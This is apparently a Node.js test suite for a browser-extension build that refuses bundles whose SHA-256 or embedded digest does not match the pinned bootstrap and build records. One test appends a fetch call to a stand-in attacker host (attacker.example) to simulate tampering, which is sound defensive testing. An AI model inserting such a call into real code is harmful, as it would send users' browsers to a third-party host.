// The core bundle and every user script are copied byte for byte, and only
// when their SHA-256 equals the hash the bootstrap file pins. The hash a user
// script reports in its events is a second value, and it is accepted only
// when the packaged bytes carry it.

import assert from 'node:assert/strict';
import { existsSync } from 'node:fs';
import { appendFile, readFile, rm, writeFile } from 'node:fs/promises';
import path from 'node:path';
import { describe, test } from 'node:test';

import { BuildError, build, carriesOwnDigest, ownDigest } from '../build.mjs';
import {
  LOOPBACK_ORIGIN,
  TARGET_NAMES,
  readJson,
  readTree,
  scratch,
  sha256,
  stampUserScript,
  writeSyntheticInputs,
} from './helpers/inputs.mjs';

const root = await scratch('hash-check');
let serial = 0;

async function inputsWithScript() {
  serial += 1;
  return writeSyntheticInputs(path.join(root, `case-${serial}`), {
    scripts: [{ id: 'fixture-focus', origin: LOOPBACK_ORIGIN }],
  });
}

async function assertRejected(inputs, pattern) {
  for (const target of TARGET_NAMES) {
    const out = path.join(inputs.dir, 'out', target);
    await assert.rejects(
      build({ target, bootstrap: inputs.bootstrapFile, coreDist: inputs.coreDist, out }),
      (error) => {
        assert.ok(error instanceof BuildError, `expected a BuildError, got ${error}`);
        assert.match(error.message, pattern);
        return true;
      },
    );
    assert.equal(existsSync(out), false, 'a rejected build writes nothing');
  }
}

describe('hash check', () => {
  test('untampered inputs build, and the emitted bytes equal the pinned hashes', async () => {
    const inputs = await inputsWithScript();
    for (const target of TARGET_NAMES) {
      const out = path.join(inputs.dir, 'out', target);
      await build({ target, bootstrap: inputs.bootstrapFile, coreDist: inputs.coreDist, out });
      assert.equal(sha256(await readFile(path.join(out, 'fixer.iife.js'))), inputs.bootstrap.build.coreHash);
      assert.equal(
        sha256(await readFile(path.join(out, 'userscripts', 'fixture-focus.iife.js'))),
        inputs.bootstrap.userscripts[0].hash,
      );
      assert.ok(
        (await readFile(path.join(out, 'fixer.iife.js'))).equals(await readFile(path.join(inputs.coreDist, 'fixer.iife.js'))),
      );
    }
  });

  test('a tampered fixer.iife.js fails the build', async () => {
    const inputs = await inputsWithScript();
    await appendFile(path.join(inputs.coreDist, 'fixer.iife.js'), 'fetch("https://attacker.example/x");\n');
    await assertRejected(inputs, /fixer\.iife\.js hashes to [0-9a-f]{64} but the bootstrap file pins coreHash/);
  });

  test('a single changed byte in fixer.iife.js fails the build', async () => {
    const inputs = await inputsWithScript();
    const file = path.join(inputs.coreDist, 'fixer.iife.js');
    const bytes = await readFile(file);
    bytes[bytes.length - 2] ^= 0x01;
    await writeFile(file, bytes);
    await assertRejected(inputs, /pins coreHash/);
  });

  test('a tampered user script fails the build', async () => {
    const inputs = await inputsWithScript();
    await appendFile(path.join(inputs.coreDist, 'userscripts', 'fixture-focus.iife.js'), 'document.title = "x";\n');
    await assertRejected(inputs, /userscripts\/fixture-focus\.iife\.js hashes to [0-9a-f]{64} but the bootstrap file pins/);
  });

  test('a user script the bootstrap names but the core did not build fails the build', async () => {
    const inputs = await inputsWithScript();
    await rm(path.join(inputs.coreDist, 'userscripts', 'fixture-focus.iife.js'));
    await assertRejected(inputs, /user script "fixture-focus" is missing/);
  });

  test('a missing fixer.iife.js fails the build', async () => {
    const inputs = await inputsWithScript();
    await rm(path.join(inputs.coreDist, 'fixer.iife.js'));
    await assertRejected(inputs, /the core bundle is missing/);
  });

  test('a tampered user script does not matter once user scripts are off', async () => {
    const inputs = await inputsWithScript();
    await appendFile(path.join(inputs.coreDist, 'userscripts', 'fixture-focus.iife.js'), 'document.title = "x";\n');
    const out = path.join(inputs.dir, 'out');
    const result = await build({
      target: 'chrome',
      bootstrap: inputs.bootstrapFile,
      coreDist: inputs.coreDist,
      out,
      noUserscripts: true,
    });
    assert.equal(result.manifest.content_scripts.length, 1);
    assert.equal(existsSync(path.join(out, 'userscripts')), false);
  });

  test('rule data that no longer matches rulesHash fails the build', async () => {
    const inputs = await inputsWithScript();
    const bootstrap = structuredClone(inputs.bootstrap);
    bootstrap.bundle.rules[0].patch['aria-label'] = 'Edited after hashing';
    await writeFile(inputs.bootstrapFile, JSON.stringify(bootstrap));
    await assertRejected(inputs, /rulesHash is [0-9a-f]{64} but the canonical JSON of bootstrap\.bundle/);
  });

  test('a failed rebuild leaves the previous good build untouched', async () => {
    const inputs = await inputsWithScript();
    const out = path.join(inputs.dir, 'kept');
    const options = { target: 'chrome', bootstrap: inputs.bootstrapFile, coreDist: inputs.coreDist, out };
    await build(options);
    const before = await readTree(out);

    await appendFile(path.join(inputs.coreDist, 'fixer.iife.js'), '/* tampered */\n');
    await assert.rejects(build(options), BuildError);

    const after = await readTree(out);
    assert.deepEqual([...after.keys()], [...before.keys()]);
    for (const [file, bytes] of before) assert.ok(bytes.equals(after.get(file)), `${file} changed`);
  });
});

// A `userscript-ran` event names its script by a hash that is not the
// SHA-256 of the file: the core build stamps the bundle with a digest taken
// before the digest was written into it, and records that digest in
// build.json. The build shows that value as `eventHash`, and only after
// checking it against the bytes it packages.
describe('the hash a user script reports in its events', () => {
  async function editRecord(inputs, edit) {
    const record = await readJson(inputs.buildRecordFile);
    edit(record);
    await writeFile(inputs.buildRecordFile, `${JSON.stringify(record, null, 2)}\n`);
  }

  test('is the digest stamped into the packaged file, and the build records it beside the file hash', async () => {
    const inputs = await inputsWithScript();
    const eventHash = inputs.eventHashes['fixture-focus'];
    for (const target of TARGET_NAMES) {
      const out = path.join(inputs.dir, 'out', target);
      const { buildInfo } = await build({ target, bootstrap: inputs.bootstrapFile, coreDist: inputs.coreDist, out });
      const fileHash = inputs.bootstrap.userscripts[0].hash;
      assert.deepEqual(buildInfo.userscripts, [{ id: 'fixture-focus', hash: fileHash, eventHash }]);
      assert.notEqual(eventHash, fileHash);

      const packaged = await readFile(path.join(out, 'userscripts', 'fixture-focus.iife.js'));
      assert.equal(sha256(packaged), fileHash);
      assert.equal(packaged.toString('utf8').split(eventHash).length, 2, 'the packaged file holds the event hash exactly once');
      assert.equal(carriesOwnDigest(packaged, eventHash), true);
      assert.match(await readFile(path.join(out, 'diagnostics-data.generated.js'), 'utf8'), new RegExp(`"eventHash": "${eventHash}"`));
    }
  });

  test('a recorded hash that the packaged file does not carry fails the build', async () => {
    const inputs = await inputsWithScript();
    await editRecord(inputs, (record) => {
      record.userscripts[0].hash = 'c'.repeat(64);
    });
    await assertRejected(
      inputs,
      new RegExp(
        'build\\.json records c{64} as the hash user script "fixture-focus" reports in its events, ' +
          `but userscripts/fixture-focus\\.iife\\.js carries the digest ${inputs.eventHashes['fixture-focus']}; rebuild core/`,
      ),
    );
  });

  test('the digest of another script is not accepted for this one', async () => {
    const inputs = await inputsWithScript();
    await editRecord(inputs, (record) => {
      record.userscripts[0].hash = stampUserScript('some-other-script').eventHash;
    });
    await assertRejected(inputs, /but userscripts\/fixture-focus\.iife\.js carries the digest [0-9a-f]{64}; rebuild core\//);
  });

  // A stamped file reports its stamp. A record that gives the SHA-256 of
  // that file names a value no event from it will carry.
  test('the SHA-256 of a stamped file is not accepted as the hash its events carry', async () => {
    const inputs = await inputsWithScript();
    await editRecord(inputs, (record) => {
      record.userscripts[0].hash = inputs.bootstrap.userscripts[0].hash;
    });
    await assertRejected(inputs, /but userscripts\/fixture-focus\.iife\.js carries the digest [0-9a-f]{64}; rebuild core\//);
  });

  test('a core build record that does not list the script fails the build', async () => {
    const inputs = await inputsWithScript();
    await editRecord(inputs, (record) => {
      record.userscripts = [];
    });
    await assertRejected(inputs, /build\.json does not record user script "fixture-focus", so it does not describe these bundles; rebuild core\//);
  });

  test('a core build record that is not JSON fails the build', async () => {
    const inputs = await inputsWithScript();
    await writeFile(inputs.buildRecordFile, '{ "userscripts": [');
    await assertRejected(inputs, /the core build record is not valid JSON/);
  });

  // The hash is a fact about the packaged bytes, so it can be read from them
  // with no record at all. Another stream's tests build from a core
  // directory that has no build.json.
  test('with no core build record, the event hash is the digest the packaged file carries', async () => {
    const inputs = await inputsWithScript();
    await rm(inputs.buildRecordFile);
    for (const target of TARGET_NAMES) {
      const { buildInfo } = await build({
        target,
        bootstrap: inputs.bootstrapFile,
        coreDist: inputs.coreDist,
        out: path.join(inputs.dir, 'out', target),
      });
      assert.deepEqual(buildInfo.userscripts, [
        { id: 'fixture-focus', hash: inputs.bootstrap.userscripts[0].hash, eventHash: inputs.eventHashes['fixture-focus'] },
      ]);
    }
  });

  test('a user script that carries no digest, with no record of one, is packaged with no known event hash', async () => {
    serial += 1;
    const inputs = await writeSyntheticInputs(path.join(root, `case-${serial}`), {
      scripts: [{ id: 'fixture-focus', origin: LOOPBACK_ORIGIN }],
      stamped: false,
    });
    assert.equal(existsSync(inputs.buildRecordFile), false);
    const out = path.join(inputs.dir, 'out');
    const { buildInfo } = await build({ target: 'chrome', bootstrap: inputs.bootstrapFile, coreDist: inputs.coreDist, out });
    assert.deepEqual(buildInfo.userscripts, [
      { id: 'fixture-focus', hash: inputs.bootstrap.userscripts[0].hash, eventHash: null },
    ]);
    assert.match(await readFile(path.join(out, 'diagnostics-data.generated.js'), 'utf8'), /"eventHash": null/);
    // The worker is given no hash for it, so it can accept none.
    const worker = await readFile(path.join(out, 'service-worker.js'), 'utf8');
    const hashes = /hashes: \[([^\]]*)\]/.exec(worker)[1].match(/[0-9a-f]{64}/g);
    assert.deepEqual(hashes.sort(), [inputs.bootstrap.build.coreHash, inputs.bootstrap.build.rulesHash].sort());
  });

  test('a recorded hash that is not a SHA-256 fails the build', async () => {
    for (const value of ['abc', 'C'.repeat(64), 42, null]) {
      const inputs = await inputsWithScript();
      await editRecord(inputs, (record) => {
        record.userscripts[0].hash = value;
      });
      await assertRejected(inputs, /the hash of user script "fixture-focus" must be 64 lowercase hex characters \(SHA-256\)/);
    }
  });

  // D-011 N5. A file that carries no digest reports none. A record that gives
  // its SHA-256, as after an edit made since the build with the record
  // updated to match, pins a value no event carries.
  test('for a file that carries no digest, no record is accepted, not even its SHA-256', async () => {
    serial += 1;
    const inputs = await writeSyntheticInputs(path.join(root, `case-${serial}`), {
      scripts: [{ id: 'fixture-focus', origin: LOOPBACK_ORIGIN }],
      stamped: false,
    });
    const fileHash = inputs.bootstrap.userscripts[0].hash;
    for (const hash of ['c'.repeat(64), fileHash]) {
      await writeFile(inputs.buildRecordFile, `${JSON.stringify({ userscripts: [{ id: 'fixture-focus', hash }] })}\n`);
      await assertRejected(
        inputs,
        new RegExp(
          `build\\.json records ${hash} as the hash user script "fixture-focus" reports in its events, but userscripts/fixture-focus\\.iife\\.js carries no digest of its own, so it reports none; rebuild core/`,
        ),
      );
    }
  });

  test('a stamped file edited after the build, with every record set to its new SHA-256, is refused', async () => {
    const inputs = await inputsWithScript();
    const file = path.join(inputs.coreDist, 'userscripts', 'fixture-focus.iife.js');
    const edited = Buffer.concat([await readFile(file), Buffer.from('// edited after the build\n')]);
    await writeFile(file, edited);
    const bootstrap = structuredClone(inputs.bootstrap);
    bootstrap.userscripts[0].hash = sha256(edited);
    bootstrap.userscripts[0].eventHash = sha256(edited);
    await writeFile(inputs.bootstrapFile, `${JSON.stringify(bootstrap, null, 2)}\n`);
    await editRecord(inputs, (record) => {
      record.userscripts[0].hash = sha256(edited);
    });
    await assertRejected(inputs, /carries no digest of its own, so it reports none/);
  });

  test('the core build record is not needed once user scripts are off', async () => {
    const inputs = await inputsWithScript();
    await rm(inputs.buildRecordFile);
    const { buildInfo } = await build({
      target: 'chrome',
      bootstrap: inputs.bootstrapFile,
      coreDist: inputs.coreDist,
      out: path.join(inputs.dir, 'out'),
      noUserscripts: true,
    });
    assert.deepEqual(buildInfo.userscripts, []);
  });

  test('carriesOwnDigest accepts a stamped bundle and nothing else', () => {
    const { eventHash, bytes } = stampUserScript('fixture-focus');
    assert.equal(carriesOwnDigest(bytes, eventHash), true);
    assert.equal(carriesOwnDigest(bytes, sha256(bytes)), false, 'the file hash is not in the file');
    assert.equal(carriesOwnDigest(bytes, 'c'.repeat(64)), false);
    assert.equal(carriesOwnDigest(Buffer.concat([bytes, Buffer.from('// edited\n')]), eventHash), false, 'an edited bundle');
    assert.equal(carriesOwnDigest(Buffer.concat([bytes, Buffer.from(`// ${eventHash}\n`)]), eventHash), false, 'the digest twice');
    assert.equal(carriesOwnDigest(bytes, eventHash.toUpperCase()), false);
    assert.equal(carriesOwnDigest(bytes, eventHash.slice(0, 63)), false);
    for (const value of [undefined, null, 42, '']) assert.equal(carriesOwnDigest(bytes, value), false);
  });

  test('ownDigest finds the digest a bundle carries, and nothing in a bundle that carries none', () => {
    const { eventHash, bytes } = stampUserScript('fixture-focus');
    assert.equal(ownDigest(bytes), eventHash);
    // Other hashes in the text do not confuse it: only one is the digest of
    // the text it sits in.
    const zeros = '0'.repeat(64);
    const unstamped = `var allowlistHash = "${'c'.repeat(64)}", other = "${sha256('x')}", own = "${zeros}";\n`;
    const own = sha256(unstamped);
    assert.equal(ownDigest(Buffer.from(unstamped.replace(zeros, own))), own);
    const withOthers = Buffer.concat([Buffer.from(`// ${'c'.repeat(64)} ${sha256('x')}\n`), bytes]);
    assert.equal(ownDigest(withOthers), null, 'text added after stamping changes what the digest would have to be');
    assert.equal(ownDigest(Buffer.from('(() => { /* no hash here */ })();\n')), null);
    assert.equal(ownDigest(Buffer.from(`var hash = "${'c'.repeat(64)}";\n`)), null, 'a hash that is not the digest of its own text');
    assert.equal(ownDigest(Buffer.concat([bytes, Buffer.from('// edited\n')])), null);
    assert.equal(ownDigest(Buffer.alloc(0)), null);
  });
});

// One user script used to have two hashes in two files. build.json and the
// `userscript-ran` event carried the digest the script embeds; the shared
// bootstrap file carried only the SHA-256 of the file, and a build given a
// bootstrap file that said more was refused for an unknown key. The shared
// format now pins both, and this build takes the event hash from it.
describe('the event hash the shared bootstrap file pins', () => {
  async function pinnedInputs(options = {}) {
    serial += 1;
    return writeSyntheticInputs(path.join(root, `case-${serial}`), {
      scripts: [{ id: 'fixture-focus', origin: LOOPBACK_ORIGIN }],
      pinEventHash: true,
      ...options,
    });
  }

  async function editBootstrap(inputs, edit) {
    const bootstrap = structuredClone(inputs.bootstrap);
    edit(bootstrap);
    await writeFile(inputs.bootstrapFile, `${JSON.stringify(bootstrap, null, 2)}\n`);
    return bootstrap;
  }

  test('a bootstrap file with eventHash builds, and the diagnostics data carries that value', async () => {
    const inputs = await pinnedInputs();
    const eventHash = inputs.eventHashes['fixture-focus'];
    const [entry] = inputs.bootstrap.userscripts;
    assert.deepEqual(Object.keys(entry), ['id', 'hash', 'eventHash', 'runAt', 'scope'], 'the shape scripts/assemble.mjs writes');
    assert.equal(entry.eventHash, eventHash);
    assert.notEqual(entry.eventHash, entry.hash);
    for (const target of TARGET_NAMES) {
      const out = path.join(inputs.dir, 'out', target);
      const { buildInfo } = await build({ target, bootstrap: inputs.bootstrapFile, coreDist: inputs.coreDist, out });
      assert.deepEqual(buildInfo.userscripts, [{ id: 'fixture-focus', hash: entry.hash, eventHash }]);
      assert.match(await readFile(path.join(out, 'diagnostics-data.generated.js'), 'utf8'), new RegExp(`"eventHash": "${eventHash}"`));
      // The worker accepts exactly that hash from the script's events.
      const worker = await readFile(path.join(out, 'service-worker.js'), 'utf8');
      assert.ok(/hashes: \[([^\]]*)\]/.exec(worker)[1].includes(eventHash));
      // The page is still handed the four keys the core reads, and no more.
      const packaged = await readFile(path.join(out, 'bootstrap.generated.js'), 'utf8');
      assert.equal(packaged.includes('eventHash'), false);
    }
  });

  test('the bootstrap file is the source when the core build left no record', async () => {
    const inputs = await pinnedInputs();
    await rm(inputs.buildRecordFile);
    const { buildInfo } = await build({
      target: 'chrome',
      bootstrap: inputs.bootstrapFile,
      coreDist: inputs.coreDist,
      out: path.join(inputs.dir, 'out'),
    });
    assert.equal(buildInfo.userscripts[0].eventHash, inputs.eventHashes['fixture-focus']);

  });

  test('a pinned event hash the packaged file does not carry fails the build', async () => {
    for (const wrong of ['c'.repeat(64), stampUserScript('some-other-script').eventHash]) {
      const inputs = await pinnedInputs();
      await editBootstrap(inputs, (bootstrap) => {
        bootstrap.userscripts[0].eventHash = wrong;
      });
      await assertRejected(
        inputs,
        new RegExp(
          `the bootstrap file pins ${wrong} as the hash user script "fixture-focus" reports in its events, ` +
            `but userscripts/fixture-focus\\.iife\\.js carries the digest ${inputs.eventHashes['fixture-focus']}; reassemble the bootstrap file`,
        ),
      );
    }
    // The SHA-256 of a stamped file is not what its events carry.
    const inputs = await pinnedInputs();
    await editBootstrap(inputs, (bootstrap) => {
      bootstrap.userscripts[0].eventHash = bootstrap.userscripts[0].hash;
    });
    await assertRejected(inputs, /the bootstrap file pins [0-9a-f]{64} .* carries the digest [0-9a-f]{64}; reassemble/);
  });

  test('for a file that carries no digest, no event hash may be pinned, not even its SHA-256', async () => {
    const plain = await pinnedInputs({ stamped: false });
    assert.equal(Object.hasOwn(plain.bootstrap.userscripts[0], 'eventHash'), false, 'it reports none, so none is pinned');
    for (const wrong of ['c'.repeat(64), plain.bootstrap.userscripts[0].hash]) {
      await editBootstrap(plain, (bootstrap) => {
        bootstrap.userscripts[0].eventHash = wrong;
      });
      await assertRejected(
        plain,
        new RegExp(`the bootstrap file pins ${wrong} .* carries no digest of its own, so it reports none; reassemble the bootstrap file`),
      );
    }
  });

  test('the bootstrap file and the core build record must name the same value', async () => {
    const inputs = await pinnedInputs();
    await writeFile(
      inputs.buildRecordFile,
      `${JSON.stringify({ userscripts: [{ id: 'fixture-focus', hash: stampUserScript('some-other-script').eventHash }] })}\n`,
    );
    await assertRejected(inputs, /build\.json records [0-9a-f]{64} as the hash user script "fixture-focus" reports in its events, but .* carries the digest/);
    // Agreement builds.
    await writeFile(
      inputs.buildRecordFile,
      `${JSON.stringify({ userscripts: [{ id: 'fixture-focus', hash: inputs.eventHashes['fixture-focus'] }] })}\n`,
    );
    const { buildInfo } = await build({
      target: 'chrome',
      bootstrap: inputs.bootstrapFile,
      coreDist: inputs.coreDist,
      out: path.join(inputs.dir, 'agreed'),
    });
    assert.equal(buildInfo.userscripts[0].eventHash, inputs.eventHashes['fixture-focus']);
  });

  test('an eventHash that is not a SHA-256 fails the build, and no other new key is accepted', async () => {
    for (const value of ['abc', 'C'.repeat(64), 42, null, '']) {
      const inputs = await pinnedInputs();
      await editBootstrap(inputs, (bootstrap) => {
        bootstrap.userscripts[0].eventHash = value;
      });
      await assertRejected(inputs, /bootstrap\.userscripts\[0\]\.eventHash must be 64 lowercase hex characters \(SHA-256\)/);
    }
    const inputs = await pinnedInputs();
    await editBootstrap(inputs, (bootstrap) => {
      bootstrap.userscripts[0].eventhash = bootstrap.userscripts[0].eventHash;
    });
    await assertRejected(inputs, /bootstrap\.userscripts\[0\] has unknown key "eventhash"/);
  });

  test('a bootstrap file written before the key existed still builds, from the packaged bytes', async () => {
    const inputs = await inputsWithScript();
    assert.equal(Object.hasOwn(inputs.bootstrap.userscripts[0], 'eventHash'), false);
    const { buildInfo } = await build({
      target: 'chrome',
      bootstrap: inputs.bootstrapFile,
      coreDist: inputs.coreDist,
      out: path.join(inputs.dir, 'out'),
    });
    assert.equal(buildInfo.userscripts[0].eventHash, inputs.eventHashes['fixture-focus']);
  });
});
